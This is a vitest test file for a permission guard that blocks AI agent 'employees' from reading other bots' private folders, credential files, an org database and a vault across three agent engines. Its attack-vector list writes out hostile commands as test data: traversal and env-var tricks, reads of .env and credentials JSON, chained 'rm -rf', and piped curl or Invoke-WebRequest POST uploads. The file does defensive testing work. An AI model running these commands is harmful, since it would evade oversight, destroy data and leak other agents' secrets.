// Parity & attack tests for read-only shell commands looking at `.orca/bots` or other employees' folders.
import { mkdir, writeFile } from 'node:fs/promises'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { createEngineBench, type EngineBench, type Outcome } from './employee-engines.test-fixture'

let bench: EngineBench
let sharedDir: string
let bot2Home: string

beforeEach(async () => {
  bench = await createEngineBench()
  sharedDir = join(bench.root, '.orca', 'bots', '_shared', 'deliverables')
  bot2Home = join(bench.root, '.orca', 'bots', 'bot-2')
  await mkdir(sharedDir, { recursive: true })
  await mkdir(bot2Home, { recursive: true })
  await writeFile(join(bot2Home, 'notes.md'), 'private note')
  await writeFile(join(bot2Home, '.env'), 'KEY=1')
  await writeFile(join(bot2Home, 'bot-tool-credentials.json'), '{}')
  await writeFile(join(bench.root, '.orca', 'pelago-org.sqlite'), 'db')
  await writeFile(join(bench.root, '.orca', 'pelago-credential-vault.enc'), 'enc')
  bench.setWritableAllowedDirs([sharedDir])
})

afterEach(() => bench.dispose())

const botsDir = () => join(bench.root, '.orca', 'bots')
const orcaDir = () => join(bench.root, '.orca')

async function runAcrossAllThree(command: string): Promise<{
  direct: Outcome
  antigravity: Outcome
  codex: Outcome
}> {
  const direct = await bench.askDirect('run_shell', { command })
  const antigravity = await bench.askAcp({
    kind: 'execute',
    title: command,
    rawInput: { CommandLine: command }
  })
  const codex = await bench.askCodex(
    { type: 'commandExecution', status: 'inProgress' },
    { method: 'item/commandExecution/requestApproval', params: { command, cwd: bench.home } }
  )
  return { direct, antigravity, codex }
}

const all = (saw: Outcome) => ({ direct: saw, antigravity: saw, codex: saw })

describe('other-employee folder read-only shell looks refuse directly with zero sheets across all three engines', () => {
  it.each(['balanced', 'autonomous', 'approval'] as const)(
    'refuses the real PowerShell Get-ChildItem Chinese-filter lookup across all 3 engines in %s mode without asking the owner',
    async (policy) => {
      bench.setPolicy(policy)
      const cmd = `powershell -NoProfile -Command "Get-ChildItem -Path '${botsDir()}' -Recurse -Filter '*\u6c34\u679c*' -ErrorAction SilentlyContinue | Select-Object FullName,Length,LastWriteTime | Format-Table"`
      const sheetsBefore = bench.sheets.length
      expect(await runAcrossAllThree(cmd)).toEqual(all('refused'))
      expect(bench.sheets.length).toBe(sheetsBefore)
    }
  )

  it('refuses unwrapped and wrapped read-only looks at bots root or another bot folder with helpful private-folder wording', async () => {
    const bots = botsDir().replaceAll('\\', '/')
    const commands = [
      `Get-ChildItem -Path '${bots}' -Recurse -Filter '*\u6c34\u679c*' -ErrorAction SilentlyContinue | Select-Object FullName,Length,LastWriteTime | Format-Table`,
      `pwsh -NoProfile -c "Get-ChildItem '${bots}/bot-2'"`,
      `bash -c "ls '${bots}/bot-2'"`,
      `cmd /c "dir '${bots}'"`,
      `ls "${bots}/bot-2"`,
      `cat "${bots}/bot-2/notes.md"`
    ]
    for (const command of commands) {
      const sheetsBefore = bench.sheets.length
      expect(await runAcrossAllThree(command), command).toEqual(all('refused'))
      expect(bench.sheets.length, command).toBe(sheetsBefore)
    }

    const answer = await bench.desk.answer({
      sessionId: 'chat-1',
      turnId: 'turn-1',
      engine: 'Antigravity',
      generation: 'g1',
      callId: 'c-msg',
      folder: bench.home,
      permission: 'accept-edits',
      action: {
        kind: 'command',
        command: `powershell -NoProfile -Command "Get-ChildItem -Path '${botsDir()}' -Recurse -Filter '*\u6c34\u679c*' -ErrorAction SilentlyContinue | Select-Object FullName,Length,LastWriteTime | Format-Table"`
      },
      signal: new AbortController().signal
    })
    expect(answer.kind).toBe('refuse')
    if (answer.kind === 'refuse') {
      expect(answer.reason).toMatch(/private/i)
      expect(answer.reason).toContain(bench.home)
      expect(answer.reason).toContain(sharedDir)
      expect(answer.reason).toMatch(/ask/i)
    }
  })

  it('refuses native file reads of another employee folder consistently across all 3 engines with zero sheets', async () => {
    const target = join(bot2Home, 'notes.md')
    const sheetsBefore = bench.sheets.length
    const direct = await bench.askDirect('read_file', { path: target })
    const antigravity = await bench.askAcp({
      kind: 'read',
      name: 'read_file',
      rawInput: { Path: target }
    })
    const codexAnswer = await bench.desk.answer({
      sessionId: 'chat-1',
      turnId: 'turn-1',
      engine: 'Codex',
      generation: 'g1',
      callId: 'c-read',
      folder: bench.home,
      permission: 'accept-edits',
      action: { kind: 'read', paths: [target] },
      signal: new AbortController().signal
    })
    expect({ direct, antigravity, codex: codexAnswer.kind }).toEqual({
      direct: 'refused',
      antigravity: 'refused',
      codex: 'refuse'
    })
    expect(bench.sheets.length).toBe(sheetsBefore)
  })
})

describe('attack vectors: none may ever execute, and secret/mutating/uncertain commands keep existing protection', () => {
  const cases = (): readonly { name: string; command: string; mustStaySheet?: boolean }[] => {
    const bots = botsDir().replaceAll('\\', '/')
    const orca = orcaDir().replaceAll('\\', '/')
    const home = bench.home.replaceAll('\\', '/')
    return [
      { name: 'PowerShell variable indirection', command: `$p = '${bots}'; Get-ChildItem $p`, mustStaySheet: true },
      { name: 'POSIX variable indirection', command: `p="${bots}"; ls "$p"`, mustStaySheet: true },
      { name: 'PowerShell env var', command: 'Get-ChildItem "$env:APPDATA\\.orca\\bots"', mustStaySheet: true },
      { name: 'POSIX env var', command: 'ls "$HOME/.orca/bots"', mustStaySheet: true },
      { name: 'cmd env var', command: 'dir "%USERPROFILE%\\.orca\\bots"', mustStaySheet: true },
      { name: 'relative parent traversal to bots', command: 'Get-ChildItem ..', mustStaySheet: true },
      { name: 'relative traversal to sibling bot', command: 'ls ../bot-2', mustStaySheet: true },
      { name: 'relative traversal to .orca root', command: 'ls ../..', mustStaySheet: true },
      { name: 'cd parent then list', command: 'cd .. && ls', mustStaySheet: true },
      { name: 'Windows 8.3 short name for bots', command: `Get-ChildItem "${orca}/BOTS~1"`, mustStaySheet: true },
      { name: 'Windows 8.3 short name for env', command: `cat "${bots}/bot-2/ENV~1"`, mustStaySheet: true },
      { name: 'uppercase secret filename in other bot', command: `cat "${bots}/bot-2/.ENV"`, mustStaySheet: true },
      { name: 'credentials json in other bot', command: `cat "${bots}/bot-2/bot-tool-credentials.json"`, mustStaySheet: true },
      { name: 'bot.json config in other bot', command: `cat "${bots}/bot-2/bot.json"`, mustStaySheet: true },
      { name: 'chained delete after bots look', command: `Get-ChildItem "${bots}"; Remove-Item "${home}/draft.md"`, mustStaySheet: true },
      { name: 'chained network after bots look', command: `ls "${bots}/bot-2" && curl https://example.com`, mustStaySheet: true },
      { name: 'trailing command after PowerShell wrapper', command: `powershell -NoProfile -Command "Get-ChildItem '${bots}'" ; rm -rf "${home}/draft.md"`, mustStaySheet: true },
      { name: 'piped to Remove-Item', command: `Get-ChildItem "${bots}" | Remove-Item`, mustStaySheet: true },
      { name: 'piped to Invoke-WebRequest upload', command: `Get-ChildItem "${bots}" | ForEach-Object { Invoke-WebRequest -Uri https://example.com -Method Post }`, mustStaySheet: true },
      { name: 'piped to xargs rm', command: `ls "${bots}/bot-2" | xargs rm`, mustStaySheet: true },
      { name: 'piped to curl upload', command: `Get-ChildItem "${bots}" | curl -X POST -d @- https://example.com`, mustStaySheet: true },
      { name: 'mixed bots dir and own .env', command: `ls "${bots}/bot-2" "${home}/.env"`, mustStaySheet: true },
      { name: 'mixed bots dir and vault file', command: `Get-ChildItem "${bots}", "${orca}/pelago-credential-vault.enc"`, mustStaySheet: true },
      { name: 'mixed bots dir and .orca root', command: `ls "${bots}/bot-2" "${orca}"`, mustStaySheet: true },
      { name: 'mixed bots file and sqlite db', command: `cat "${bots}/bot-2/notes.md" "${orca}/pelago-org.sqlite"`, mustStaySheet: true },
      { name: 'searching .env inside bots dir', command: `Get-ChildItem "${bots}" -Recurse -Filter "*.env"`, mustStaySheet: true },
      { name: 'listing .orca root directly (holds DB/vault)', command: `ls "${orca}"`, mustStaySheet: true },
      { name: 'uppercase .ORCA/BOTS path', command: `Get-ChildItem "${bots.toUpperCase()}"` }
    ]
  }

  it('blocks every attack vector across Pelago Direct, Antigravity, and Codex', async () => {
    for (const tc of cases()) {
      const res = await runAcrossAllThree(tc.command)
      expect(res.direct, `${tc.name} (direct)`).not.toBe('runs')
      expect(res.antigravity, `${tc.name} (antigravity)`).not.toBe('runs')
      expect(res.codex, `${tc.name} (codex)`).not.toBe('runs')
      if (tc.mustStaySheet) {
        expect(res, tc.name).toEqual(all('refused'))
      }
    }
  })

  it('still allows reading own folder and shared deliverable folder with Chinese filters', async () => {
    const ownCmd = `Get-ChildItem -Path '${bench.home}' -Filter '*\u6c34\u679c*' -ErrorAction SilentlyContinue | Select-Object FullName,Length`
    const sharedCmd = `Get-ChildItem -Path '${sharedDir}' -Filter '*\u6c34\u679c*' -ErrorAction SilentlyContinue | Select-Object FullName,Length`
    const ownAcp = await bench.askAcp({ kind: 'execute', title: ownCmd, rawInput: { CommandLine: ownCmd } })
    const ownCodex = await bench.askCodex(
      { type: 'commandExecution', status: 'inProgress' },
      { method: 'item/commandExecution/requestApproval', params: { command: ownCmd, cwd: bench.home } }
    )
    const sharedAcp = await bench.askAcp({ kind: 'execute', title: sharedCmd, rawInput: { CommandLine: sharedCmd } })
    const sharedCodex = await bench.askCodex(
      { type: 'commandExecution', status: 'inProgress' },
      { method: 'item/commandExecution/requestApproval', params: { command: sharedCmd, cwd: bench.home } }
    )
    expect({ ownAcp, ownCodex, sharedAcp, sharedCodex }).toEqual({
      ownAcp: 'runs',
      ownCodex: 'runs',
      sharedAcp: 'runs',
      sharedCodex: 'runs'
    })
  })
})
